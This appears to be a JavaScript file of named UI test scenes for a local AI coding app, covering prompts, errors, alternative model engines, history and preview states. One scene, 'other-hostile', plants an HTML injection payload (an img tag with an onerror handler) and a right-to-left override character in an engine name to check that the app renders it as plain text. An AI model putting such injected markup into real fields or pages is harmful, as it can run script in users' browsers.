  'question-cards': () => asking({ id: 'ask1', kind: 'form', title: 'What should I repair?', html: CARDS }, { todos: [], helpers: [] }),
  'question-text': () => asking({ id: 'ask1', kind: 'text', title: 'What should the page be called?', hint: 'My Expense Tracker', preset: '' }, { todos: [], helpers: [] }),
  'question-long': () => asking({ id: 'ask1', kind: 'text', title: 'Change the text of the help page', long: true, preset: 'Type an amount and press Add.\nYour list is kept on this Mac.' }, { todos: [], helpers: [] }),
  'question-secret': () => asking({ id: 'ask1', kind: 'text', title: 'Password for the test page', hint: 'Password', secret: true }, { todos: [], helpers: [] }),
  'question-confirm': () => asking({ id: 'ask1', kind: 'confirm', title: 'Remove the old notes?', message: 'old-notes.txt is no longer used by the page.' }, { todos: [], helpers: [] }),
  // Ends
  done: () => done({ side: 'preview' }),
  'done-closed': () => done(),
  'done-checking': () => { const scene = done({ side: 'checks' }); scene.snapshots[S1] = { items: [...FINISHED, { ...RESULT, checks: checks('ok', 'ok', 'running', 'running', 'running') }], live: { phase: 'wrapping' } }; scene.sessions = sessions({ phase: 'wrapping' }); return scene; },
  stopped: () => ended([...FINISHED.slice(0, -2), { ...RESULT, state: 'stopped', summary: '', files: 1, checks: [], ms: 96000 }], {}, { last: { ...LAST, state: 'stopped' } }),
  error: () => ended([...FINISHED.slice(0, -2), { id: 'n1', kind: 'notice', request: 3, at: NOW - 5 * min, level: 'error', code: 'model_error', text: 'HTTP 500 from model "qwen4-35b": out of memory' }, { ...RESULT, state: 'error', summary: '', files: 0, checks: [], ms: 12000 }], {}, { last: { ...LAST, state: 'error', files: 0 } }),
  'own-off': () => done(OWN_OFF),
  // Another engine instead of oMLX
  other: () => withOther(done(), 'ollama'),
  'other-lmstudio': () => withOther(done(), 'lmstudio'),
  'other-llamacpp': () => withOther(done(), 'llamacpp'),
  'other-start': () => ({ ...base({ watch: null }), ...other('ollama') }),
  'other-small': () => withOther(done(), 'too-small'),
  'other-rests': () => withOther(done(), 'ollama', { prefs: { ...PREFS, model: 'gemma4:12b' } }),
  'other-plain-small': () => { const scene = withOther(done(), 'plain'); scene.omlx.models[0].context = 8192; return scene; },
  'other-searching': () => withOther(done(), 'searching'),
  'other-busy': () => withOther(done(), 'busy'),
  'other-empty': () => withOther(done(), 'no-models'),
  'other-off': () => withOther(done(), 'off'),
  'other-changed': () => withOther(done(), 'changed'),
  'other-key': () => withOther(done(), 'needs-key'),
  'other-no-model': () => withOther(done(), 'ollama', { prefs: { ...PREFS, model: 'qwen4-35b' } }),
  // The name comes from a program that Capiz did not make: it stays text.
  'other-hostile': () => { const scene = withOther(done(), 'off'); for (const at of [scene.omlx, scene.mac]) at.other.name = `<img src=x onerror="document.title='hit'">\n\u202eand more ${'words '.repeat(30)}`; return scene; },
  'setup-other-unknown': () => base({ ...other('off'), ...atStart, omlx: { state: 'unknown', models: [] } }),
  'setup-other-searching': () => base({ ...other('searching'), ...atStart }),
  'setup-other-off': () => base({ ...other('off'), ...atStart }),
  'setup-other-changed': () => base({ ...other('changed'), ...atStart }),
  'setup-other-key': () => base({ ...other('needs-key'), ...atStart }),
  'setup-other-busy': () => base({ ...other('busy'), ...atStart }),
  'setup-other-empty': () => base({ ...other('no-models'), ...atStart }),
  'setup-other-model': () => base({ ...other('ollama', { prefs: { ...PREFS, model: '' } }), ...atStart }),
  'setup-other-omp': () => base({ ...other('ollama'), ...atStart, omp: { state: 'none', tested: '19.8.14' } }),
  broken: () => ended([...FINISHED.slice(0, -2), { ...RESULT, state: 'stopped', summary: '', files: 1, checks: [] }], {}, { phase: 'broken', error: 'stopped_itself' }),
  'copy-failed': () => ended([...EARLIER, user(3, 9 * min, REQUEST), { id: 'n1', kind: 'notice', request: 3, at: NOW - 9 * min, level: 'warn', code: 'copy_failed' }, { ...RESULT, point: false }]),
  notices: () => ended([...EARLIER, user(3, 9 * min, '/usage'), { id: 'n1', kind: 'notice', request: 3, at: NOW - 9 * min, level: 'info', text: 'This conversation: 49,800 of 131,072 tokens\nRequests: 3' }, { id: 'n2', kind: 'notice', request: 3, at: NOW - 8 * min, level: 'warn', code: 'too_long' }]),
  // Side views
  changes: () => done({ side: 'changes' }),
  'changes-none': () => done({ side: 'changes', changes: {} }),
  checks: () => done({ side: 'checks' }),
  history: () => done({ side: 'history' }),
  'going-back': () => done({ side: 'history', look: { back: CHANGES[3].changes.slice(0, 3), yours: ['index.html'] }, then: ({ go }) => { go.goBack(3); } }),
  'went-back': () => done({ side: 'history', points: [{ request: 4, session: S1, at: NOW - min, text: '', files: 3, undo: true, to: 3 }, ...POINTS], snapshots: { [S1]: { items: [...FINISHED, RESULT].map((item) => (item.request === 3 ? { ...item, gone: true } : item)), live: { phase: 'idle' } } } }),
  restoring: () => done({ side: 'history', sessions: sessions({ phase: 'restoring' }) }),
  'no-copies': () => done({ side: 'history', points: [], projects: [{ ...PROJECTS[0], copies: 'none', copiesWhy: 'copies_none' }, ...PROJECTS.slice(1)] }),
  phone: () => done({ side: 'preview', preview: { ...PREVIEW, size: 'phone' } }),
  point: () => done({ side: 'preview', preview: { ...PREVIEW, point: true } }),
  pointed: () => done({ side: 'preview', point: { tag: 'p', selector: '#left', text: 'Over budget by $61.65!', rect: [22, 210, 180, 24] } }),
  // An answer that ended badly while another engine is used, one scene for each code that has to do with it
  ...Object.fromEntries(['omlx_missing', 'omlx_off', 'omlx_other', 'needs_key', 'bad_key', 'no_model', 'no_memory', 'busy', 'start_failed'].map((code) => [`other-error-${code}`, () => withOther(failedWith(code), 'ollama')])),
  'preview-pages': () => done({ side: 'preview', preview: { ...CLOSED }, find: { pages: ['index.html', 'help/index.html', 'print.html'], ports: [{ port: 5173, name: 'vite' }] } }),
  'mac-app': () => done({ find: { pages: [], ports: [], apps: ['build/Focus Timer.app'] } }),
  'no-preview': () => done({ side: 'preview', preview: { ...CLOSED }, find: { pages: [], ports: [] } }),
  'preview-failed': () => done({ side: 'preview', preview: { state: 'failed', path: 'index.html', size: 'mac', point: false, error: 'bad_request' } }),
  // More
  goal: () => atWork({ goal: { objective: 'Every month has a budget and the checks pass', state: 'active', used: 81200, budget: 200000 }, helpers: [] }),
  'goal-paused': () => base({ snapshots: { [S1]: { items: [...FINISHED, RESULT], live: { phase: 'idle', goal: { objective: 'Every month has a budget and the checks pass', state: 'paused', used: 81200 } } } } }),
  'menu-project': () => done({ then: ({ views }) => views.composer.open('project') }),
  'menu-model': () => done({ then: ({ views }) => views.composer.open('model') }),
  'menu-mode': () => done({ then: ({ views }) => views.composer.open('mode') }),
  'menu-slash': () => done({ then: ({ views }) => views.composer.open('slash') }),
  long: () => atWork({}, { snapshots: { [S1]: { items: longSession(), older: true, live: working().live } } }),
  elsewhere: () => done({ sessions: sessions({ last: LAST }, { phase: 'waiting', asks: 1 }), asks: [{ id: 'ask9', session: S3, kind: 'confirm', title: 'Remove the old sound?', at: NOW, cut: false }] }),
  'folder-gone': () => done({ projects: [{ ...PROJECTS[0], missing: true }, ...PROJECTS.slice(1)] }),
  tight: () => done({ snapshots: { [S1]: { items: [...FINISHED, RESULT], live: { phase: 'idle', context: { used: 124000, max: 131072, percent: 95 }, tidying: true } } } }),
};
